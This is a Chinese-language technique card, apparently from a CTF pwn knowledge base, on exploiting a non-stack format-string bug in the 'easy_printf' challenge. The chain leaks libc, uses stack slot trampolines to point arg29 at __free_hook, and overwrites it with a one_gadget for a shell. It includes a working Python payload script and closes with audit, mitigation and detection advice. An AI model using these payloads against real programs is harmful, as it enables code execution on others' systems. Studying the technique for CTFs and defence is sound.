---
id: binary-pwn-format-string-nonstack-argslot-freehook-one-gadget
title: 非栈上格式化字符串：改写返回地址参数槽为 __free_hook，再经该槽多轮写入 one_gadget
type: scenario
domain: binary
path: binary/pwn/format-string
technique: nonstack-format-string-argslot-value-rewrite-freehook-one-gadget
aliases:
- easy_printf 格式化字符串
- 非栈上格式化字符串打 free_hook
- 参数槽改写为任意写指针
- rbp 附近跳板 8/10 偏移
- __libc_start_main+240 槽利用
tags:
- pwn
- format-string
- non-stack
- free-hook
- one-gadget
- hhn
- hn
- pointer-trampoline
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-14'
verification:
  verified_by: verifier-V713
  verified_at: '2026-11-14T00:21:45+08:00'
  notes: 已对照原文与13张图核对：easy_printf 13 轮 printf(buf)、%18$p 泄 libc、arg8/arg10 跳板改 arg29 槽值为 __free_hook、再 %29$hn/%29$hhn 分段落 og、1/16 爆破均与图文一致（图06 arg29 原值 __libc_start_main+240、图09 free_hook=og 已证实）。修正：原文 exp 中 0x5f1168 是 arg18 所泄露 libc 指针的偏移，并非 __libc_start_main+240 偏移（据图该返回地址偏移约 0x20840），已改正卡内利用步骤与 PoC 注释。未验证点：PoC 未本机复跑；跳板索引与 num=0x48 为样本实测值；正面/负面触发与远程爆破概率未实测。
---

## 一句话结论

当 64 位程序把用户输入读入 `.bss` 缓冲区后直接 `printf(buf)`（格式串不在栈上）且提供足够多次格式化输出时，可先 `%18$p` 泄露 libc；再借 rbp 附近两个现成指针参数槽（本例 arg8/arg10）作跳板，把另一个保存 `__libc_start_main+240` 返回地址值的参数槽（arg29）分两段改写成 `__free_hook` 地址，使 `%29$hn` 变成指向 `__free_hook` 的任意写；随后交替“跳板微调该指针 + `%29$hn`/`%29$hhn` 分段写”，把 `__free_hook` 覆写为 one_gadget，程序最后 `free()` 时触发 getshell。远程 ASLR 下需对 `__free_hook` 低 16 位中变化的半字节做 1/16 爆破。

## 原理

- **非栈上限制**：格式串位于 `.bss`，攻击者无法像栈上格式串那样把目标地址附在输入尾部让某个参数槽引用；但 `printf` 的变参仍从当前调用现场的栈上取，栈上现成的指针槽可以充当写指针。
- **现成的“伪指针槽”**：main 返回地址 `__libc_start_main+240` 作为普通栈槽存在（本例为第 29 个参数槽，值是一个 libc 代码地址）。直接 `%29$n` 会去写只读的 libc 代码段；但如果先把这个槽里的**值**从 libc 代码地址改成可写数据地址 `__free_hook`，arg29 就变成一个合法的任意写指针，之后所有 `%29$hn`/`%29$hhn` 都落到 `__free_hook` 上。
- **用两个跳板改 arg29 的值**：rbp 附近存在两个指针参数槽（本例 arg8、arg10）。`%8$hhn` 只写 1 字节，用来微调跳板指针所指的位置；`%10$hn` 写 2 字节，用来分段改写目标槽的值。先 `%8$hhn` 定位到 arg29 值的最低 2 字节，`%10$hn` 写入 `__free_hook` 低 16 位；再 `%8$hhn` 把跳板指针 +2，`%10$hhn` 写入 `__free_hook` 次低字节。两段合计改写 arg29 的值为 `__free_hook`。
- **分段写 one_gadget**：`%<one_gadget低16位>c%29$hn` 先把 `__free_hook` 低 2 字节改成 one_gadget 低 16 位；随后用跳板把 arg29 的值由 `__free_hook` 调成 `__free_hook+2`，再 `%29$hn` 写 bits16–31；继续 +4/+5 用 `%29$hhn` 补齐高字节（同一 libc 下 one_gadget 与 `__free_hook` 的高 2 字节相同，只需低 4 字节准确）。
- **`%n` 写值由输出宽度决定**：每次只能“增加”已输出字符数，所以多字节目标必须拆成多轮、按从低到高的顺序写；`%hhn` 写 1 字节、`%hn` 写 2 字节，是唯一可靠粒度（非栈上环境通常不稳定，最多写 2 字节/次）。
- **触发点**：main 结束前 `free(s2)`，`__free_hook` 已被改成 one_gadget，free 路径直接跳转执行。
- **远程爆破**：`__free_hook` 在 libc 内的偏移固定，低 12 位稳定，但第 13–16 位随 ASLR 变化；因此 payload 中 `__free_hook` 低 16 位需按 1/16 概率重连尝试。

## 触发条件

- 存在 `printf(用户可控缓冲区)`，缓冲区在 `.bss`/堆而非栈上，且程序提供多次格式化输出机会（本例 13 次）。
- 栈上同时存在：至少两个可写/可微调的指针跳板槽，以及一个保存 libc 返回地址（如 `__libc_start_main+240`）且可作为 `%k$n` 参数槽的栈槽。
- glibc 仍保留 `__free_hook`（2.34 之前），且程序会调用 `free()` 触发。
- 需要先泄露 libc 基址（本例 `%18$p`）；PIE 与 Canary 不影响该链（无栈溢出、格式串利用不经过 Canary）。

## 利用步骤

1. 输入进入漏洞函数：本例先 `read` 0x3C 字节与 base64 明文 `TokameinE_is_the_best_pwner` 比较，需先提供该明文。
2. 第一轮 `%18$p` 泄露一个 libc 指针，减去该指针在 libc 中的固定偏移（本例 0x5f1168）得到 libc 基址；注意 0x5f1168 是 arg18 所泄露指针的偏移，并非 `__libc_start_main+240` 的偏移（arg29 槽中的该返回地址只作为待改写的槽值，不用于计算基址），据此计算 one_gadget 与 `__free_hook`。
3. 用 gdb 确认跳板与目标参数索引：arg8、arg10 为 rbp 附近的指针槽，arg29 槽的值为 `__libc_start_main+240`（本地偏移 0x48 对应跳板微调值）。
4. 两组“`%8$hhn` 调指针 + `%10$hn` 写 2 字节”，把 arg29 槽的值改成 `__free_hook`。
5. 用 `%29$hn` 写 one_gadget 低 2 字节；跳板把 arg29 值调成 `+2` 后写 bits16–31；再 `+4`/`+5` 补高字节。
6. 退出 13 轮循环，main 执行 `free(s2)`，`__free_hook` 指向 one_gadget，获得 shell。

## PoC

```python
# 关键 payload（原文 easy_printf，libc 偏移与跳板索引为样本实测值）
sla('What do you want to say?\n', '%18$p')
libcbase = int(r(12), 16) - 0x5f1168          # arg18 所泄露 libc 指针的偏移
og        = libcbase + 0x4527a               # one_gadget
free_hook = libcbase + libc.sym['__free_hook']
num = 0x48                                    # gdb 确定的跳板微调值

# 阶段 1：把 arg29 槽的值（原 __libc_start_main+240）改成 __free_hook
sla('What do you want to say?\n', '%' + str(num) + 'c%8$hhn')
sla('What do you want to say?\n', '%' + str(free_hook & 0xffff) + 'c%10$hn')
sla('What do you want to say?\n', '%' + str(num + 2) + 'c%8$hhn')
sla('What do you want to say?\n', '%' + str((free_hook >> 16) & 0xff) + 'c%10$hhn')

# 阶段 2：经 %29$hn 把 __free_hook 写成 one_gadget
sla('What do you want to say?\n', '%' + str(og & 0xffff) + 'c%29$hn')
sla('What do you want to say?\n', '%' + str(num) + 'c%8$hhn')
sla('What do you want to say?\n', '%' + str(0xaa) + 'c%10$hhn')        # arg29 -> free_hook+2
sla('What do you want to say?\n', '%' + str((og >> 16) & 0xffff) + 'c%29$hn')
sla('What do you want to say?\n', '%' + str(0xac) + 'c%10$hhn')        # arg29 -> free_hook+4
sla('What do you want to say?\n', '%' + str((free_hook >> 32) & 0xff) + 'c%29$hhn')
sla('What do you want to say?\n', '%' + str(0xad) + 'c%10$hhn')        # arg29 -> free_hook+5
sla('What do you want to say?\n', '%' + str((free_hook >> 40) & 0xff) + 'c%29$hhn')
```

## 变体与关联

- 目标槽若保存的是其他 libc 代码指针（如 `__libc_start_main+243`），同样可先改值为 `__malloc_hook`/`__free_hook`/`.fini_array` 等可写地址，再用带 `$` 的 `%n` 写。
- 若栈上没有可直接微调的跳板，可先用一次 `%p` 泄露栈地址，再用 `%hn` 把某个栈指针槽改成目标参数槽地址（参见 `binary-pwn-format-string-nonstack-pointer-chain-got-overwrite`）。
- 有限次数场景需先改循环计数变量以扩充机会（参见 `binary-pwn-format-string-limited-nonstack-loop-condition-byte-rop`）。

## 检测与防御

- 代码审计：禁止 `printf(user_input)`，改用 `printf("%s", user_input)` 或长度受限的 `snprintf`。
- 编译缓解：`-D_FORTIFY_SOURCE=2 -fstack-protector-strong -pie -fPIE` 与 Full RELRO；新 glibc（>=2.34）已移除 `__free_hook`/`__malloc_hook`。
- 运行时：检测单次连接内大量 `%<数字>c%...$hn` 模式与超长输出；对反复重连（1/16 爆破特征）做限速。
